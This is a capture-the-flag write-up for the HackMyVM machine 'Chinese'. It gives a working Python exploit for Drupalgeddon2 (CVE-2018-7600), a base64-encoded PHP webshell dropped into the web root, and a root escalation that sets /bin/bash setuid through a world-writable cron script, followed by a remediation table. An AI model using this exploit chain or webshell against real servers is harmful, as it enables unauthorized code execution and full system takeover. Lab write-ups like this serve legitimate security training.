# Chinese Write-up

| Field | Value |
| --- | --- |
| Platform | HackMyVM |
| Machine | Chinese |
| Difficulty | Easy |
| Services | `22/tcp` OpenSSH 6.7p1, `80/tcp` Apache 2.4.10 + Drupal 7.57, `111/tcp` rpcbind, `55913/tcp` rpc.statd |
| Vulnerability | CVE-2018-7600 (Drupalgeddon2), CWE-732 world-writable script run by root cron |
| Date | 2026-12-01 |

The box is bridged on the same Wi-Fi as Kali, so the router hands out its IP and the address changes between boots. The web root runs Drupal 7.57, which is vulnerable to Drupalgeddon2, so two HTTP requests are enough to run commands as `www-data`. The web folder also holds a hint that points at brute-forcing the login and uploading a module, but the CVE skips all of that. From there, `/opt/task.sh` is world-writable and root runs it every minute from cron, so one line in that file turns `/bin/bash` setuid and both flags fall out.

The web step is CVE-2018-7600. The root step has no CVE; it is CWE-732, a script any local user can write that root cron runs every minute.

```mermaid
flowchart LR
    A["Wi-Fi 2<br/>192.168.1.5/24"] -->|"nmap /24 -p22"| B["192.168.1.7<br/>Drupal 7.57"]
    B -->|"seed user_pass<br/>then render name/#value"| C["www-data<br/>webshell.php"]
    C -->|"task.sh world-writable<br/>cron runs as root"| D["/bin/bash setuid"]
    D --> E["root"]
```

## 1. Finding the IP

The box is bridged to the same Wi-Fi as Kali, so the router hands out its IP and the address changes between boots. The console does not display the address, and the box drops ICMP, so ping gives no answer. The method used here is a scan of the whole subnet on port 22 from Kali.

Because the box drops ICMP, `-Pn` keeps the scan independent of the discovery probes. `-n` skips reverse DNS, and `--open` makes nmap print only hosts with port 22 open:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -n -p22 --open 192.168.1.0/24
```

The matching block contains the line `Nmap scan report for 192.168.1.7` and a port line showing `22/tcp open`. Once the IP is found, step 2 scans every port on that address.

`--open` already filters out hosts whose port 22 is closed. If you still want `grep`, give the `22/tcp open` pattern two or three lines of context (`-B 2` or `-B 3`) instead of five, because five lines can pull in the closing lines of the previous host.

## 2. Nmap

The box drops ICMP, so `-Pn` keeps the scan independent of the discovery probes. Without `-Pn`, nmap can still find the host through TCP probes to ports 80 and 443, but the result then depends on which ports happen to be open. Full SYN scan from Kali:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -sS -p- -T4 --min-rate 4000 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-01 09:00 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0030s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
55913/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 13.97 seconds
```

Port `55913` has no service name until nmap asks the portmapper. Version detection covers all four ports:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -sT -sC -sV -p 22,80,111,55913 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-01 09:03 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0011s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)
| ssh-hostkey:
|   1024 64:cb:cb:c4:71:64:07:91:29:a7:81:da:00:ca:cd:7d (DSA)
|   2048 99:20:30:59:a7:03:9e:fa:9d:12:bb:39:64:54:0a:0b (RSA)
|   256 6a:c9:ba:44:fc:d2:d5:b0:27:bf:f8:71:3b:23:2a:38 (ECDSA)
|_  256 cb:2c:93:2b:30:d2:03:25:f0:6b:84:c2:de:12:8d:09 (ED25519)
80/tcp    open  http    Apache httpd 2.4.10 ((Debian))
| http-robots.txt: 36 disallowed entries (15 shown)
| /includes/ /misc/ /modules/ /profiles/ /scripts/
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt
|_/LICENSE.txt /MAINTAINERS.txt
|_http-title: Welcome to 192.168.226.134 | 192.168.226.134
|_http-server-header: Apache/2.4.10 (Debian)
|_http-generator: Drupal 7 (http://drupal.org)
111/tcp   open  rpcbind 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          33801/udp   status
|   100024  1          47180/tcp6  status
|   100024  1          49627/udp6  status
|_  100024  1          55913/tcp   status
55913/tcp open  status  1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done at 2026-12-01 09:03 +0700; 1 IP address (1 host up) scanned in 16.82 seconds
```

Four things stand out:

- `OpenSSH 6.7p1` with `deb8u4` points at Debian 8 on an Apache 2.4.10 base, so the box is old and version-based web exploits are worth a try.
- Port 80 runs Drupal 7, and `robots.txt` lists the usual entry points (`CHANGELOG.txt`, `install.php`, `cron.php`).
- Port `55913` is `rpc.statd` (RPC #100024), exposed because `rpcbind` listens there. The port is dynamic and only shows up through `rpcinfo`.
- The page title still says `192.168.226.134`, the address the image was built on. That mismatch comes from the machine itself, not a redirect.

Port 80 serves the Drupal site:

<img src="chinese-web.png" alt="Drupal site served on port 80 at 192.168.1.7" width="100%">

## 3. Drupal 7.57 to RCE

`/CHANGELOG.txt` names the exact release:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.7/CHANGELOG.txt | head

Drupal 7.57, 2018-02-21
-----------------------
- Fixed security issues (multiple vulnerabilities). See SA-CORE-2018-001.

Drupal 7.56, 2017-06-21
-----------------------
- Fixed security issues (access bypass). See SA-CORE-2017-003.

Drupal 7.55, 2017-06-07
```

<img src="changelog.png" alt="Drupal 7.57 shown in CHANGELOG.txt" width="100%">

The fix for CVE-2018-7600 landed in 7.58, so 7.57 is the last vulnerable release of the 7 line. That gap is the whole plan: the version itself is the exploit, and the 7.x form API needs two requests instead of one.

The request most public PoCs send (`element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax`) is the Drupal 8 path. Against this box it returns only the register form:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -X POST "http://192.168.1.7/?q=user/register&element_parents=account%2Fmail%2F%23value&ajax_form=1&_wrapper_format=drupal_ajax" \
  --data "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id" -o /dev/null -w "%{http_code} %{size_download}\n"
200 8466
```

Both numbers come from `-w`: HTTP 200 and 8466 bytes of HTML, with no command output.

Drupal 7 needs two requests. The first one seeds the `user_pass` form with a render array that carries `#post_render`. The second asks the file AJAX endpoint to render the `name/#value` subtree, which fires the callback.

The runner below does both steps without exploit-db or Metasploit:

```python
#!/usr/bin/env python3
import re, html, sys, urllib.parse, urllib.request

B = "http://192.168.1.7"

def send(u, d=None):
    r = urllib.request.Request(u, data=urllib.parse.urlencode(d).encode() if d else None)
    with urllib.request.urlopen(r, timeout=20) as x:
        return x.read().decode("utf-8", "ignore")

def run(cmd):
    q = urllib.parse.quote(cmd, safe="")
    page = send(B + "/?q=user/password&name%5B%23post_render%5D%5B%5D=passthru"
                   "&name%5B%23markup%5D=" + q + "&name%5B%23type%5D=markup",
                {"form_id": "user_pass", "_triggering_element_name": "name"})
    bid = re.search(r'name="form_build_id" value="([^"]+)"', page).group(1)
    res = html.unescape(send(B + "/?q=file/ajax/name/%23value/" + bid,
                             {"form_build_id": bid}))
    print(re.sub(r"<[^>]+>", "", res.split('[{"command"')[0]))

run(" ".join(sys.argv[1:]))
```

Save it as `d7.py`, make it executable, then run it:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nano d7.py
# paste the code above, then Ctrl+O, Enter, Ctrl+X

┌──(nothspec㉿Nothspec)-[~]
└─$ chmod +x d7.py
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ./d7.py "id; hostname; uname -r"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
3.16.0-6-amd64
```

The form id changes on every run, which is why the runner reads it back from the first response instead of hardcoding it.

---

## 4. Shell as www-data

A command per request is enough for enumeration, but a webshell is easier to use. Base64 keeps the PHP tags away from the shell and the URL encoder:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ./d7.py "echo PD9waHAKaWYoaXNzZXQoJF9HRVRbJ2NtZCddKSl7CiAgICBlY2hvICI8cHJlPiI7CiAgICBzeXN0ZW0oJF9HRVRbJ2NtZCddKTsKICAgIGVjaG8gIjwvcHJlPiI7Cn0KPz4= | base64 -d > /var/www/html/webshell.php; ls -l /var/www/html/webshell.php"
-rw-r--r-- 1 www-data www-data 98 Dec  1 12:33 /var/www/html/webshell.php
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=id; hostname"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
```

Every reply comes wrapped in `<pre>`, so the wrapper is left out from here on.

The web folder also carries the machine's own hint:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/html/hint.txt"

[Clue]
1. Try brute-force the Drupal login page.
2. Administrator can install modules via archive upload.
3. Once you gain web access, look for path to root.
```

<img src="hint-web.png" alt="hint.txt in the web root with the intended path" width="100%">

That is the intended route: brute force the login, install a module from an archive, get PHP execution. The CVE reaches the same `www-data` shell in two requests, so the login step never happens.

<img src="login-web.png" alt="Drupal login page the hint points at" width="100%">

The user flag sits next to the web root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/user.txt"
--- Objective Secured ---
```

---

## 5. Root via cron and a writable script

With a shell as `www-data`, the next question is what root leaves writable and what it runs on a schedule, so the first stop is `/opt` and the cron table:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=ls -la /opt; grep task /etc/crontab"
total 12
drwxr-xr-x  2 root root 4096 Sep 13 08:04 .
drwxr-xr-x 30 root root 4096 Oct 29 21:02 ..
-rwxrwxrwx  1 root root   12 Sep 13 10:44 task.sh
* * * * * root /opt/task.sh
```

`task.sh` is owned by root and writable by everyone, and cron runs it every minute as root. Its original content is a bare shebang:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /opt/task.sh"
#!/bin/bash
```

A reverse shell works, but the box does not need one. Turn `/bin/bash` setuid instead:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=printf '#!/bin/bash\nchmod +s /bin/bash\n' > /opt/task.sh; ls -l /opt/task.sh"
-rwxrwxrwx 1 root root 31 Dec  1 10:44 /opt/task.sh
```

Wait for the next minute tick, then check:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=ls -l /bin/bash"
-rwsr-sr-x 1 root root 1029624 Nov  6  2016 /bin/bash
```

`bash -p` keeps the setuid privileges, so the shell is root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=/bin/bash -p -c 'id; hostname'"
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
chinese
```

---

## 6. Flags

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/user.txt"
--- Objective Secured ---

┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=/bin/bash -p -c 'cat /root/root.txt'"
--- Objective Secured ---
```

| Flag | Path | Note |
| --- | --- | --- |
| User | `/var/www/user.txt` | readable as `www-data`, so the webshell gets it before privesc |
| Root | `/root/root.txt` | readable by root only, so it needs the setuid shell |

---

## 7. What went wrong, and how to fix it

| # | Finding | Impact | Fix |
| --- | --- | --- | --- |
| 1 | Drupal core left at 7.57 | CVE-2018-7600 gives unauthenticated code execution | Update to the last 7.x release or move off Drupal 7 |
| 2 | `/opt/task.sh` is world-writable and root cron runs it | Any local user becomes root | `chmod 755`, keep it owned by root, and keep cron scripts out of writable paths |
| 3 | `hint.txt` in the web root describes the intended attack path | Points an attacker at the login brute force and module upload | Keep notes out of the docroot |
| 4 | `rpcbind` and `rpc.statd` exposed on 111 and 55913 | Extra pre-auth surface that a web server does not need | Disable `rpcbind` or block the ports |
| 5 | Debian 8 base with OpenSSH 6.7p1 | End of life, no security updates | Upgrade the OS |

So two mistakes decide the box: an old Drupal anyone can reach, and a root cron script anyone can write.
